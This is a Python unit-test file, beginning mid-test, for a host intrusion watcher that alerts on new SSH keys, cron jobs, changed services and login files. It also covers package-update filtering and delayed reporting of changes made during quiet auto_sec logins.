                (".ssh/authorized_keys", "/home/deploy", "deploy", "/home/deploy/.ssh/authorized_keys"),
                ("%h/.ssh/keys", "/home/deploy/", "deploy", "/home/deploy/.ssh/keys"),
                ("/etc/ssh/%u/%%/%u", "/home/deploy", "deploy", "/etc/ssh/deploy/%/deploy"),
                ("//etc//ssh/./keys/../%u", "/x", "u", "/etc/ssh/u"), ("keys", "/", "sys", "/keys"),
                ("/etc/ssh/%U", "/root", "root", ""), ("%i", "/root", "root", ""), ("/x/%", "/root", "root", ""),
                ("%k/x", "/root", "root", ""), ("/a\0b", "/root", "root", ""), ("/" + "k" * 1000, "/root", "root", "")):
            self.assertEqual(mod.key_file(pattern, home, account), want, pattern)
        # at most 8 patterns; none is no file; a comment line and other words that only begin like it are not read
        os.unlink(self.lab.path("/etc/ssh/sshd_config.d/50-keys.conf"))
        os.unlink(self.lab.path("/etc/ssh/sshd_config.d/50-keys.conf.bak"))
        self.lab.write("/etc/ssh/sshd_config", "AuthorizedKeysFile none NONE\n#AuthorizedKeysFile /x\nAuthorizedKeysFiles /y\n"
                       "AuthorizedKeysCommandUser nobody\nauthorizedkeyscommand none\n"
                       + "".join("AuthorizedKeysFile /k/%d /k/%d\n" % (n, n) for n in range(12)))
        self.assertEqual(self.w.places.key_patterns(), (["/k/%d" % n for n in range(8)], False))
        self.assertEqual(mod.KEY_PATTERNS, 8)
        self.w.places.check_now()
        self.lab.notices()
        self.assertEqual(self.w.status()["notes"], [])
        # a program that hands out the keys: nothing can be watched there, and status says so (also after a restart)
        note = "the SSH server asks a program for keys (AuthorizedKeysCommand): keys from that program are not watched"
        self.lab.write("/etc/ssh/sshd_config", "AuthorizedKeysCommand /usr/local/bin/keys-from-ldap %u\nAuthorizedKeysCommandUser nobody\n")
        self.assertEqual(self.look(), ["The SSH server's settings were changed: /etc/ssh/sshd_config"])
        self.assertEqual(self.w.status()["notes"], [note])
        self.restart()
        self.assertEqual(self.w.status()["notes"], [note])
        self.lab.write("/etc/ssh/sshd_config", "AuthorizedKeysCommand=None\n")
        self.assertEqual(self.look(), ["The SSH server's settings were changed: /etc/ssh/sshd_config"])
        self.assertEqual(self.w.status()["notes"], [])

    def test_a_place_that_cannot_be_read(self):
        """a folder that cannot be read for a moment is not taken for empty: nothing is "new" when it is back"""
        if os.geteuid() == 0:
            self.skipTest("root can read every folder")
        self.lab.write("/etc/cron.d/second", "# x\n")
        self.assertEqual(self.look(), ["A new scheduled job: /etc/cron.d/second"])
        os.chmod(self.lab.path("/etc/cron.d"), 0)
        self.addCleanup(os.chmod, self.lab.path("/etc/cron.d"), 0o755)
        self.assertEqual(self.look(), [])
        self.assertIn("/etc/cron.d/second", self.places()["files"])
        self.assertEqual(self.w.status()["problems"], ["some of the watched places could not be read at " + mod.stamp(self.lab.clock.t)])
        os.chmod(self.lab.path("/etc/cron.d"), 0o755)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.w.status()["problems"], [])
        # the same for the accounts: an /etc/passwd that is gone for a moment makes no account, no home and no key new
        rsa, _fp = made_key("ssh-rsa", 5)
        self.lab.write("/home/deploy/.ssh/authorized_keys", rsa + "\n", 0o600)
        self.assertEqual(len(self.look()), 1)
        os.rename(self.lab.path("/etc/passwd"), self.lab.path("/etc/passwd-"))
        self.assertEqual(self.look(), [])
        self.assertEqual(self.w.status()["problems"],
                         ["the host's /etc/passwd cannot be read: the accounts and their files are not watched"])
        os.rename(self.lab.path("/etc/passwd-"), self.lab.path("/etc/passwd"))
        self.assertEqual(self.look(), [])
        self.assertEqual(self.w.status()["problems"], [])
        self.assertEqual(self.w.places.count["errors"], 2)
        self.w.places.count["errors"] = 0                  # (counted on purpose in this test)

    def test_the_cap(self):
        """at most 5000 watched files: more are not watched, and status says so"""
        old = mod.MAX_FILES
        self.addCleanup(setattr, mod, "MAX_FILES", old)
        mod.MAX_FILES = len(self.places()["files"]) + 2
        for n in range(6):
            self.lab.write("/etc/logrotate.d/x%d" % n, "# x\n")
        got = []
        seen = self.lab.touched(lambda: got.extend(self.look()))
        self.assertEqual(len(got), 2)
        self.assertEqual(self.w.status()["notes"], ["more than %d files in the watched places: 4 are not watched" % mod.MAX_FILES])
        self.assertEqual(self.w.status()["problems"], [])
        # (only files that are there are counted, and one that finds no room is looked at, not read)
        self.assertEqual((seen.count(self.lab.path("/etc/logrotate.d/x5")), seen.count(self.lab.path("/etc/logrotate.d/x0")) > 1), (1, True))
        # what a mount hides is kept as it was only while there is room for it
        self.assertEqual(len(self.places()["files"]), mod.MAX_FILES)
        self.lab.mounts(("/home/deploy/.ssh", "fuse.x"))
        self.w.places.check_now()
        self.lab.notices()
        self.assertEqual(len(self.places()["files"]), mod.MAX_FILES)

    def test_an_odd_baseline_file(self):
        """a places.json that is damaged or holds odd values does not stop the watcher: it starts with a new first look"""
        for body in ("{", "[]", '{"t": "soon", "files": []}', '{"t": 5, "files": {"/etc/crontab": "x", "/etc/passwd": [1, 2]}, '
                     '"accounts": [], "admins": {"a": 1}, "shadow": 7, "keys": {"/x": ["root", "abc"]}, "wait": [], "quiet": [[1], "x", ["a", "b"]]}'):
            self.lab.write("/var/lib/auto-sec/breakin/places.json", body)
            self.restart(stop=False)
            self.assertEqual(self.look(), [])
            self.lab.write("/etc/cron.d/after%d" % len(body), "# x\n")
            self.lab.clock.t += 1000
            self.assertEqual(len(self.look()), 1)

    def test_one_new_key_names_itself_for_a_lock_button(self):
        """0.9: the alert about ONE new SSH key carries a hint (act=lock_key, user, fp); with two new keys, or a key line that is not shown, there is none"""
        rsa, rsa_fp = made_key("ssh-rsa", 7, "deploy@laptop")
        ed2, ed2_fp = made_key("ssh-ed25519", 10, "backup key")
        ec, ec_fp = made_key("ecdsa-sha2-nistp256", 8)

        def hint():
            return tuple(self.last.get(k) for k in ("act", "user", "fp")) + tuple(k in self.last for k in ("unit", "ses", "app"))

        # one new key: the hint names the account and the fingerprint, the one ssh-keygen prints
        self.lab.write("/root/.ssh/authorized_keys", KEY + "\n" + rsa + "\n")
        self.assertEqual(len(self.look()), 1)
        self.assertEqual(hint(), ("lock_key", "root", "SHA256:" + rsa_fp, False, False, False))
        self.assertRegex(self.last["fp"], r"^SHA256:[A-Za-z0-9+/]{43}$")
        # one new key and another change in the same look: still one key, still the hint
        self.lab.write("/home/deploy/.ssh/authorized_keys", 'no-pty,command="/bin/true x" ' + ed2 + "\n")
        self.lab.write("/etc/cron.d/also", "* * * * * root /bin/true\n")
        self.assertEqual(len(self.look()), 2)
        self.assertEqual(hint(), ("lock_key", "deploy", "SHA256:" + ed2_fp, False, False, False))
        # two new keys in one message: "this key" would mean nothing. No hint.
        ed3, _fp3 = made_key("ssh-ed25519", 12)
        self.lab.write("/root/.ssh/authorized_keys", KEY + "\n" + rsa + "\n" + ec + "\n" + ed3 + "\n")
        self.assertEqual(len(self.look()), 2)
        self.assertEqual(hint(), (None, None, None, False, False, False))
        # a change that is no key: no hint
        self.lab.write("/etc/cron.d/more", "* * * * * root /bin/true\n")
        self.assertEqual(self.look(), ["A new scheduled job: /etc/cron.d/more"])
        self.assertEqual(hint(), (None, None, None, False, False, False))
        # a key that goes away is never an alert (this is what locking a key looks like from here)
        self.lab.write("/root/.ssh/authorized_keys", KEY + "\n# auto_sec locked this key (x, button 0123abcd): " + rsa + "\n" + ec + "\n")
        self.assertEqual(self.look(), [])


class TestPackages(WithPlaces):
    def setUp(self):
        super().setUp()
        self.unit = "[Unit]\nDescription=nginx 1.26\n[Service]\nExecStart=/usr/sbin/nginx\n"
        self.rotate = "/var/log/nginx/*.log {\n weekly\n}\n"
        self.records({"/etc/logrotate.d/nginx": self.rotate}, {"lib/systemd/system/nginx.service": self.unit})

    def records(self, conffiles, files, mtime=None):
        """dpkg's own records: the Conffiles: block of its status file, and a package's .md5sums file."""
        def md5(text):
            return hashlib.md5(text.encode()).hexdigest()
        self.lab.write("/var/lib/dpkg/status", (
            "Package: cron\nStatus: install ok installed\nConffiles:\n /etc/crontab 0123456789abcdef0123456789abcdef\n"
            " /etc/gone newconffile\nDescription: process scheduling daemon\n\n"
            "Package: nginx-common\nStatus: install ok installed\nConffiles:\n%s /etc/nginx/old %s obsolete\n"
            "Description: small, powerful, scalable web/proxy server\n /etc/logrotate.d/nginx is in this text too\n"
            % ("".join(" %s %s\n" % (name, md5(text)) for name, text in sorted(conffiles.items())), "f" * 32)),
            mtime=mtime if mtime is not None else T0 - 86400)
        self.lab.write("/var/lib/dpkg/info/nginx-common.md5sums", "".join(
            "%s  %s\n" % (md5(text), name) for name, text in sorted(files.items())) + "%s  usr/share/doc/nginx/copyright\n" % ("a" * 32))
        self.lab.write("/var/lib/dpkg/info/nginx-common.list", "/etc\n/etc/logrotate.d/nginx\n")
        self.lab.write("/var/lib/dpkg/lock", "")
        self.lab.write("/var/lib/dpkg/lock-frontend", "")

    def test_what_the_package_ships_is_an_update(self):
        """a changed file that holds what its Debian package ships sends nothing and is counted; one that differs sends"""
        self.lab.write("/usr/lib/systemd/system/nginx.service", self.unit)       # dpkg knows it as lib/systemd/system/...
        self.lab.write("/etc/logrotate.d/nginx", self.rotate)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.w.places.count["package"], 2)
        self.assertEqual(self.w.status()["counts"]["package_changes"], 2)
        self.assertEqual(self.look(), [])
        self.lab.write("/etc/logrotate.d/nginx", self.rotate + "# and a line of somebody's own\n")
        self.lab.write("/usr/lib/systemd/system/nginx.service", self.unit + "ExecStartPost=/tmp/x\n")
        self.assertEqual(self.look(), ["A service was changed: /usr/lib/systemd/system/nginx.service",
                                       "A file that runs by itself was changed: /etc/logrotate.d/nginx"])
        # a new file of a package, and a new file nobody ships
        new = "/var/log/app/*.log {\n}\n"
        self.records({"/etc/logrotate.d/nginx": self.rotate, "/etc/logrotate.d/app": new}, {})
        self.lab.write("/etc/logrotate.d/app", new)
        self.lab.write("/etc/logrotate.d/other", new)
        self.assertEqual(self.look(), ["A new file that runs by itself: /etc/logrotate.d/other"])
        self.assertEqual(self.w.places.count["package"], 3)

    def test_the_records_are_read_only_when_needed(self):
        """dpkg's records are read only when a file under /etc or a unit folder changed, and again only when they changed"""
        self.lab.write("/root/.bashrc", "# root's\n# changed\n")
        self.assertEqual(self.look(), ["A file that runs at every login was changed: /root/.bashrc"])
        self.assertEqual(self.w.places.dpkg, (None, {}))
        self.lab.write("/etc/logrotate.d/nginx", self.rotate)
        self.assertEqual(self.look(), [])
        _stamp, index = self.w.places.dpkg
        self.assertEqual(index, {"/etc/logrotate.d/nginx": {hashlib.md5(self.rotate.encode()).hexdigest()},
                                 "/etc/crontab": {"0123456789abcdef0123456789abcdef"}, "/etc/nginx/old": {"f" * 32},
                                 "/lib/systemd/system/nginx.service": {hashlib.md5(self.unit.encode()).hexdigest()}})
        self.lab.write("/etc/crontab", "# changed\n")
        self.look()
        self.assertIs(self.w.places.dpkg[1], index)

    def test_dpkg_is_at_work(self):
        """the file differs and dpkg is at work: the look waits for dpkg's records, 10 minutes at most"""
        t = self.lab.clock.t
        new = self.rotate + " rotate 14\n"
        self.records({"/etc/logrotate.d/nginx": self.rotate}, {}, mtime=t + 50)      # dpkg wrote its status 10 s ago ...
        self.lab.write("/etc/logrotate.d/nginx", new)                                # ... and the new file is there already
        self.assertEqual(self.look(), [])
        self.assertEqual(self.places()["wait"], {"/etc/logrotate.d/nginx": t + 60})
        self.records({"/etc/logrotate.d/nginx": new}, {}, mtime=t + 100)             # now the records know the new file
        self.assertEqual(self.look(), [])
        self.assertEqual(self.places()["wait"], {})
        self.assertEqual(self.w.places.count["package"], 1)
        self.assertEqual(self.look(), [])
        # a file that never matches is said after 10 minutes, also while dpkg still works
        self.lab.write("/etc/logrotate.d/nginx", new + "# not from the package\n")
        for n in range(10):
            self.records({"/etc/logrotate.d/nginx": new}, {}, mtime=self.lab.clock.t + 55)
            self.assertEqual(self.look(), [], n)
        self.records({"/etc/logrotate.d/nginx": new}, {}, mtime=self.lab.clock.t + 55)
        self.assertEqual(self.look(), ["A file that runs by itself was changed: /etc/logrotate.d/nginx"])
        self.assertEqual(self.places()["wait"], {})
        # dpkg is not at work: said at the next look
        self.lab.clock.t += 400
        self.lab.write("/etc/logrotate.d/nginx", "# again\n")
        self.assertEqual(self.look(), ["A file that runs by itself was changed: /etc/logrotate.d/nginx"])

    def test_dpkgs_lock_is_held(self):
        """somebody holds dpkg's lock: dpkg is at work. Asking who holds it locks nothing"""
        holder = subprocess.Popen([sys.executable, "-c", (
            "import fcntl, sys, time\nfh = open(sys.argv[1], 'r+')\nfcntl.lockf(fh, fcntl.LOCK_EX)\n"
            "print('held', flush=True)\ntime.sleep(60)\n"), self.lab.path("/var/lib/dpkg/lock-frontend")], stdout=subprocess.PIPE)
        self.addCleanup(holder.wait)
        self.addCleanup(holder.kill)
        self.assertEqual(holder.stdout.readline(), b"held\n")
        self.assertTrue(self.w.places.dpkg_busy(self.lab.clock.t))
        self.lab.write("/etc/logrotate.d/nginx", "# during apt\n")
        self.assertEqual(self.look(), [])
        holder.kill()
        holder.wait()
        self.assertFalse(self.w.places.dpkg_busy(self.lab.clock.t))
        # nobody holds it: this test can take it itself, so the question left no lock behind
        with open(self.lab.path("/var/lib/dpkg/lock-frontend"), "r+") as fh:
            import fcntl
            fcntl.lockf(fh, fcntl.LOCK_EX | fcntl.LOCK_NB)
        self.assertEqual(self.look(), ["A file that runs by itself was changed: /etc/logrotate.d/nginx"])
        # no dpkg on this host at all: a changed file is simply said
        shutil.rmtree(self.lab.path("/var/lib/dpkg"))
        self.lab.write("/etc/logrotate.d/nginx", "# no dpkg\n")
        self.assertEqual(self.look(), ["A file that runs by itself was changed: /etc/logrotate.d/nginx"])


class TestQuiet(WithPlaces):
    def change(self, n):
        self.lab.write("/etc/cron.d/change%d" % n, "* * * * * root /usr/local/bin/job\n")
        return "A new scheduled job: /etc/cron.d/change%d" % n

    def quiet(self):
        return [line.split(": ", 1)[1] for line in self.w.status()["quiet_changes"]]

    def span(self, first, last):
        """The line of the note that says when the changes were seen."""
        return "from %s to %s" % (mod.both_times(first), mod.both_times(last))

    def login(self, n=7, leader=4999, mark="q"):
        """A login that begins now, and what the sender said about it."""
        self.lab.session(n, leader, self.lab.clock.t)
        if mark:
            self.lab.marker(leader, mark, self.lab.clock.t)

    def logout(self, n=7):
        os.unlink(self.lab.path("/run/systemd/sessions/%s" % n))

    def test_a_quiet_login_is_alive(self):
        """a quiet login's session is alive: what changed is written down for the next plan, not sent at that time"""
        t = self.lab.clock.t
        self.login()
        one = self.change(1)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.quiet(), [one])
        self.assertEqual(self.w.status()["quiet_changes"], [time.strftime("%Y-%m-%d %H:%M UTC", time.gmtime(t + 60)) + ": " + one])
        self.assertEqual(self.places()["quiet"], [[t + 60, one]])
        self.assertEqual(self.w.status()["counts"]["places_quiet"], 1)
        # the session has ended: for 90 seconds its changes are still its own
        self.logout()
        two = self.change(2)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.quiet(), [one, two])
        three = self.change(3)
        # two minutes after it was last seen: this change is sent, and the two that were not are told after it
        self.assertEqual(self.both(), ([three], [one, two]))
        self.assertEqual(self.quiet(), [one, two])
        # the list for the plan survives a restart, keeps the last 20, and forgets after a week
        self.login(8, 5100)
        for n in range(25):
            self.change(10 + n)
        self.assertEqual(self.look(), [])
        self.assertEqual(len(self.quiet()), 20)
        self.restart()
        self.assertEqual(len(self.quiet()), 20)
        self.logout(8)
        alert, told = self.both(8 * 86400)
        self.assertEqual((alert, len(told), told[-1]), ([], 21, "... and 5 more"))
        self.assertEqual(self.quiet(), [])

    def test_what_was_not_sent_is_told_afterwards(self):
        """place changes that were not sent are told in ONE note (tag info), at the first look where no quiet login, no run and no first 15 minutes hold any more"""
        t = self.lab.clock.t
        self.login()
        one = self.change(1)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.places()["untold"], {"lines": [one], "count": 1, "first": t + 60, "last": t + 60})
        self.assertEqual(self.look(), [])                  # the login goes on, nothing changes: nothing is told yet
        two = self.change(2)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.places()["untold"], {"lines": [one, two], "count": 2, "first": t + 60, "last": t + 180})
        self.assertEqual(self.look(), [])
        self.logout()                                      # (it was seen alive at the look before: 60 s ago at the next one)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.w.status()["counts"]["places_told"], 0)
        # 120 s after the login was last seen, and nothing else has changed: the note, alone
        self.assertEqual(self.both(), ([], [one, two]))
        self.assertEqual(self.note["tag"], "info")
        self.assertEqual(self.note["text"], "\n".join([
            "Watched places changed while auto_sec itself was at work (a run, a quiet login, or the first 15 minutes "
            "after the watcher was installed):",
            "- A new scheduled job: /etc/cron.d/change1",
            "- A new scheduled job: /etc/cron.d/change2",
            self.span(t + 60, t + 180),
            "Nothing to do if that was your auto_sec run. If no run was going on then, look at the server now."]))
        self.assertEqual(self.note["short"], time.strftime("%H:%M UTC", time.gmtime(t + 360))
                         + " watched places changed during an auto_sec run or a quiet login: 2 change(s)")
        self.assertEqual(self.note["ts"], "%d" % (t + 360))
        # told once: the list is empty again, in the file too; the list for the plan stays as it is
        self.assertEqual(self.places()["untold"], {"lines": [], "count": 0, "first": 0, "last": 0})
        self.assertEqual(self.look(), [])
        self.assertEqual(self.look(3600), [])
        counts = self.w.status()["counts"]
        self.assertEqual((counts["places_told"], counts["places_quiet"], counts["places_said"]), (2, 2, 0))
        self.assertEqual(self.quiet(), [one, two])
        # a note is not an alert: "last alert" does not move
        self.assertEqual(self.w.status()["last_alert"], 0)
        # one change only: "1 change(s)", and from and to are the same moment
        self.login(8, 5100)
        three = self.change(3)
        self.assertEqual(self.look(), [])
        self.logout(8)
        when = self.lab.clock.t
        self.assertEqual(self.both(120), ([], [three]))
        self.assertEqual(self.note["text"].split("\n")[-2], self.span(when, when))
        self.assertTrue(self.note["short"].endswith(" quiet login: 1 change(s)"), self.note["short"])

    def test_untold_changes_survive_a_restart(self):
        """the watcher stops while something is untold: nothing is told at the stop; the next watcher tells it, under the same rule"""
        t = self.lab.clock.t
        self.login()
        one = self.change(1)
        self.assertEqual(self.look(), [])
        two = self.change(2)
        self.assertEqual(self.look(), [])
        self.w.stop()
        self.assertEqual(self.lab.notices(), [])           # not at stop
        self.assertEqual(self.places()["untold"], {"lines": [one, two], "count": 2, "first": t + 60, "last": t + 120})
        self.w = self.watcher()                            # a new watcher; the quiet login is still there
        self.assertEqual(self.lab.notices(), [])
        self.assertEqual(self.look(), [])
        self.restart(stop=False)                           # killed this time
        self.assertEqual(self.look(), [])
        self.logout()
        self.assertEqual(self.look(), [])                  # the 90 seconds after its end
        self.restart()
        self.assertEqual(self.lab.notices(), [])
        three = self.change(3)
        # this watcher never saw the login: nothing holds any more. The alert first, then the note.
        self.assertEqual(self.both(), ([three], [one, two]))
        self.assertEqual(self.note["text"].split("\n")[-2], self.span(t + 60, t + 120))
        self.assertEqual(self.w.status()["counts"]["places_told"], 2)
        self.assertEqual(self.places()["untold"], {"lines": [], "count": 0, "first": 0, "last": 0})
        self.restart()
        self.assertEqual(self.look(), [])                  # and it is not told a second time

    def test_the_note_lists_20_changes(self):
        """the note lists at most 20 changes and counts the rest; however long the lines are, its last two lines are there"""
        t = self.lab.clock.t
        self.login()
        first = [self.change(10 + n) for n in range(12)]
        self.assertEqual(self.look(), [])
        more = [self.change(30 + n) for n in range(13)]
        self.assertEqual(self.look(), [])
        base = self.places()["untold"]
        self.assertEqual((len(base["lines"]), base["count"], base["first"], base["last"]), (20, 25, t + 60, t + 120))
        self.logout()
        alert, told = self.both(120)
        self.assertEqual(alert, [])
        self.assertEqual(told, sorted(first) + sorted(more)[:8] + ["... and 5 more"])
        self.assertEqual(self.note["text"].split("\n")[-2], self.span(t + 60, t + 120))
        self.assertTrue(self.note["short"].endswith(" quiet login: 25 change(s)"), self.note["short"])
        self.assertEqual(self.w.status()["counts"]["places_told"], 25)
        # exactly 20: no "... and" line
        self.login(8, 5100)
        for n in range(20):
            self.change(50 + n)
        self.assertEqual(self.look(), [])
        self.logout(8)
        alert, told = self.both(120)
        self.assertEqual((alert, len(told)), ([], 20))
        self.assertFalse(any(line.startswith("...") for line in told))
        # 20 lines of 200 characters and more do not fit into one message: fewer are listed, all are counted
        self.login(9, 5200)
        for n in range(20):
            self.lab.write("/etc/cron.d/%02d%s" % (n, "x" * 190), "# job\n")
        self.assertEqual(self.look(), [])
        self.logout(9)
        alert, told = self.both(120)
        self.assertEqual(alert, [])
        self.assertLess(len(told), 15)
        self.assertEqual(told[-1], "... and %d more" % (20 - (len(told) - 1)))
        self.assertLess(len(self.note["text"]), 3000)
        self.assertTrue(self.note["short"].endswith(" quiet login: 20 change(s)"), self.note["short"])

    def test_untold_changes_in_a_damaged_file(self):
        """what places.json says about untold changes is never trusted: odd values are made harmless, the note still comes"""
        self.login()
        one = self.change(1)
        self.assertEqual(self.look(), [])
        self.w.stop()
        self.logout()
        base = self.places()
        for odd in ({"lines": [one, 7, None, "a\x1b[31mb\nc" + "y" * 500], "count": "many", "first": -5, "last": float("inf")},
                    {"lines": "none", "count": 3, "first": 1e300, "last": 2},
                    {"lines": [one] * 50, "count": -4, "first": [], "last": {}},
                    "untold", None, 5, ["x"]):
            base["untold"] = odd
            with open(self.lab.path("/var/lib/auto-sec/breakin/places.json"), "w") as fh:
                json.dump(base, fh)
            self.w = self.watcher()
            alert, told = self.both(600)
            self.assertEqual(alert, [])
            if isinstance(odd, dict):
                self.assertTrue(told, odd)
                self.assertLessEqual(len(told), 21)
                self.assertTrue(all(len(line) <= 300 for line in told))
                self.assertNotIn("\x1b", self.note["text"])
                self.assertIn("\nfrom 20", self.note["text"])          # a time of this century, whatever the file said
                self.assertEqual(self.places()["untold"], {"lines": [], "count": 0, "first": 0, "last": 0})
            else:
                self.assertEqual(told, [])                             # not a list of untold changes at all: there are none
            self.assertEqual(self.w.places.count["errors"], 0)
            self.assertEqual(self.look(), [])
            base = self.places()

    def test_a_quiet_login_counts_for_one_hour(self):
        """a quiet login takes place changes out of alert 2 only in its first 60 minutes: a session that is left open hides nothing after that"""
        t = self.lab.clock.t
        self.login()
        self.assertEqual(self.look(1800), [])
        one = self.change(1)
        self.assertEqual(self.look(1700), [])              # 58 minutes and 20 seconds after it began: still its own
        self.assertEqual(self.quiet(), [one])
        two = self.change(2)
        self.assertEqual(self.look(90), [])                # 59:50
        self.assertEqual(self.quiet(), [one, two])
        # one hour and 50 seconds: the session is alive, its marker says quiet, and still the change is sent,
        # and what the hour took in is told
        three = self.change(3)
        self.assertEqual(self.both(), ([three], [one, two]))
        self.assertEqual(self.note["text"].split("\n")[-2], self.span(t + 3500, t + 3590))
        self.assertEqual(self.quiet(), [one, two])
        four = self.change(4)
        self.assertEqual(self.look(86400), [four])         # a day later, the session still open
        self.assertEqual(mod.QUIET_SPAN, 3600)
        # exactly at the limit: 3599 s is inside, 3600 s is not
        self.login(8, 5100)
        self.assertEqual(self.look(3539), [])
        five = self.change(5)
        self.assertEqual(self.look(), [])                  # 3599 s
        self.assertEqual(self.quiet()[-1], five)
        six = self.change(6)
        self.assertEqual(self.both(1), ([six], [five]))    # 3600 s
        # a new quiet login (the next auto_sec run) counts again, while the old session is still open
        self.login(9, 5200)
        seven = self.change(7)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.quiet()[-1], seven)

    def test_a_login_that_is_not_quiet(self):
        """a login that sent an alert, a login the sender said nothing about, a marker of an older login: the change is sent"""
        t = self.lab.clock.t
        self.lab.session(7, 4999, t)
        self.lab.marker(4999, "l", t)
        self.assertEqual([self.change(1)], self.look())
        self.lab.session(8, 5000, t)                       # no marker at all
        self.assertEqual([self.change(2)], self.look())
        self.lab.session(9, 5001, self.lab.clock.t)
        self.lab.marker(5001, "q", self.lab.clock.t - 86400)       # yesterday's login of a process with the same number
        self.assertEqual([self.change(3)], self.look())
        self.lab.write("/var/lib/auto-sec/detect/logins/5001", "x 1 root\n")
        self.assertEqual([self.change(4)], self.look())
        self.lab.write("/var/lib/auto-sec/detect/logins/5001", "q\n")
        self.assertEqual([self.change(5)], self.look())
        self.lab.write("/var/lib/auto-sec/detect/logins/5001", "q %d root\n" % 10 ** 30)
        self.assertEqual([self.change(50)], self.look())
        self.lab.write("/var/lib/auto-sec/detect/logins/5001", "q -5 root\n")
        self.assertEqual([self.change(51)], self.look())
        self.assertEqual(self.quiet(), [])
        # the marker comes late (the sender needed a moment): from then on the session is quiet
        self.lab.marker(5001, "q", self.lab.clock.t - 110)
        six = self.change(6)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.quiet(), [six])

    def test_a_marker_that_turns_quiet(self):
        """the sender first took a login for a loud one and learned better a few seconds later: the marker is read again"""
        self.login(mark="l")
        self.assertEqual([self.change(1)], self.look())
        self.lab.marker(4999, "q", self.lab.clock.t - 60)  # the login's own time, not the time of writing
        two = self.change(2)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.quiet(), [two])
        # and a quiet one stays quiet for the watcher: it is not read again
        self.lab.marker(4999, "l", self.lab.clock.t - 120)
        three = self.change(3)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.quiet(), [two, three])

    def test_the_senders_own_marker(self):
        """the marker as auto-sec-detect itself writes it (its own code, run in the lab): "l" is a loud login, "q" a quiet one, and no other file is left"""
        sender = detect.Sender.__new__(detect.Sender)      # only its marker writer is used: no settings, no network
        sender.conf, sender.now = {"breakin": True}, self.lab.clock
        sender.marks, sender.next_prune, sender.mark_said = None, 0.0, 0.0
        t = self.lab.clock.t
        self.lab.session(7, 4999, t)
        sender.mark(("sshd", 4999), {"t": t + 0.7, "user": "root"}, False)
        self.assertEqual(self.lab.read("/var/lib/auto-sec/detect/logins/4999"), ("l %d root\n" % t).encode())
        self.assertEqual([self.change(1)], self.look())
        sender.mark(("sshd", 4999), {"t": t + 0.7, "user": "root"}, True)      # sshd's line came late: quiet after all
        self.assertEqual(self.lab.read("/var/lib/auto-sec/detect/logins/4999"), ("q %d root\n" % t).encode())
        two = self.change(2)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.quiet(), [two])
        self.assertEqual(os.listdir(self.lab.path("/var/lib/auto-sec/detect/logins")), ["4999"])
        # the console login of an account: the same marker under the number of login's process
        self.lab.session(8, 611, self.lab.clock.t, user="deploy", rhost="", service="login")
        sender.mark(("login", 611), {"t": self.lab.clock.t, "user": "deploy"}, False)
        self.logout()
        self.assertEqual(self.both(120), ([], [two]))
        self.assertEqual([self.change(3)], self.look())

    def test_the_marker_has_the_time_of_its_login(self):
        """a marker counts only when its time is the session's start (5 minutes either way), also for a session file without a start time"""
        t = self.lab.clock.t
        self.assertEqual(mod.MARK_NEAR, 300)
        # with REALTIME in the session file: 301 s off is another login's marker, 300 s is this one's
        self.lab.session(7, 4999, t)
        self.lab.marker(4999, "q", t - 301)
        self.assertEqual([self.change(1)], self.look())
        self.lab.marker(4999, "q", t + 301)
        self.assertEqual([self.change(2)], self.look())
        self.lab.marker(4999, "q", t + 300)
        self.change(3)
        self.assertEqual(self.look(), [])
        self.logout()
        self.assertEqual(self.both(200)[1], ["A new scheduled job: /etc/cron.d/change3"])
        # without REALTIME the file's own time is the start: the same rule, no marker is taken as it is
        t = self.lab.clock.t
        self.lab.session(8, 5002, t, realtime=False)
        self.lab.marker(5002, "q", t - 5000)
        self.assertEqual([self.change(4)], self.look())
        self.lab.marker(5002, "q", t - 301)
        self.assertEqual([self.change(5)], self.look())
        self.lab.marker(5002, "l", t)
        self.assertEqual([self.change(6)], self.look())
        self.lab.marker(5002, "q", t - 300)
        seven = self.change(7)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.quiet()[-1], seven)

    def test_what_is_not_a_marker(self):
        """the sender's temporary file "0.new", a session without a leader, a process number no kernel gives out: never read as a marker"""
        t = self.lab.clock.t
        for name in ("0.new", "0", "4194304", "99999999999999999999"):
            self.lab.write("/var/lib/auto-sec/detect/logins/" + name, "q %d root\n" % t, 0o600)
        self.lab.session(7, 0, t)
        self.assertEqual([self.change(1)], self.look())
        self.lab.session(8, 4194304, t)
        self.assertEqual([self.change(2)], self.look())
        self.lab.session(9, 99999999999999999999, t)
        self.assertEqual([self.change(3)], self.look())
        self.assertEqual([s["leader"] for _n, s in sorted(self.w.sessions.seen.items())], [0, 0, 0])
        # the largest number there is
        self.lab.session(10, 4194303, t)
        self.lab.marker(4194303, "q", t)
        four = self.change(4)
        self.assertEqual(self.look(), [])
        self.assertEqual(self.quiet(), [four])
        self.assertEqual(mod.PID_MAX, 4194303)

    def test_a_short_quiet_session_between_two_looks(self):
        """a quiet session that came and went between two looks: the programs it started gave it away"""
        t = self.lab.clock.t
        self.lab.session(7, 4999, t + 10)
        self.lab.marker(4999, "q", t + 10)
        self.lab.clock.t = t + 12
        self.ran(5005, 4999, "/usr/bin/python3.12", ["/usr/bin/python3", "/root/.ansible/tmp/x/AnsiballZ_copy.py"],
                 cgroup="/user.slice/user-0.slice/session-7.scope")
        one = self.change(1)
        self.lab.clock.t = t + 20
        os.unlink(self.lab.path("/run/systemd/sessions/7"))        # gone again, 40 s before the look
        self.assertEqual(self.look(40), [])
        self.assertEqual(self.quiet(), [one])
        self.assertEqual(self.both(), ([], [one]))         # a minute later it is told

    def test_a_quiet_login_that_left_something_running(self):
        """the person of a quiet login has logged out, a program of theirs runs on (nohup, tmux): that session is not "alive" for ever"""
        t = self.lab.clock.t
        self.lab.session(7, 4999, t)
        self.lab.marker(4999, "q", t)
        one = self.change(1)
        self.assertEqual(self.look(), [])                  # logged in: quiet
        self.lab.session(7, 4999, t, state="closing")      # logged out; the session stays because of the program
        two = self.change(2)
        self.assertEqual(self.look(), [])                  # the 90 seconds after its end
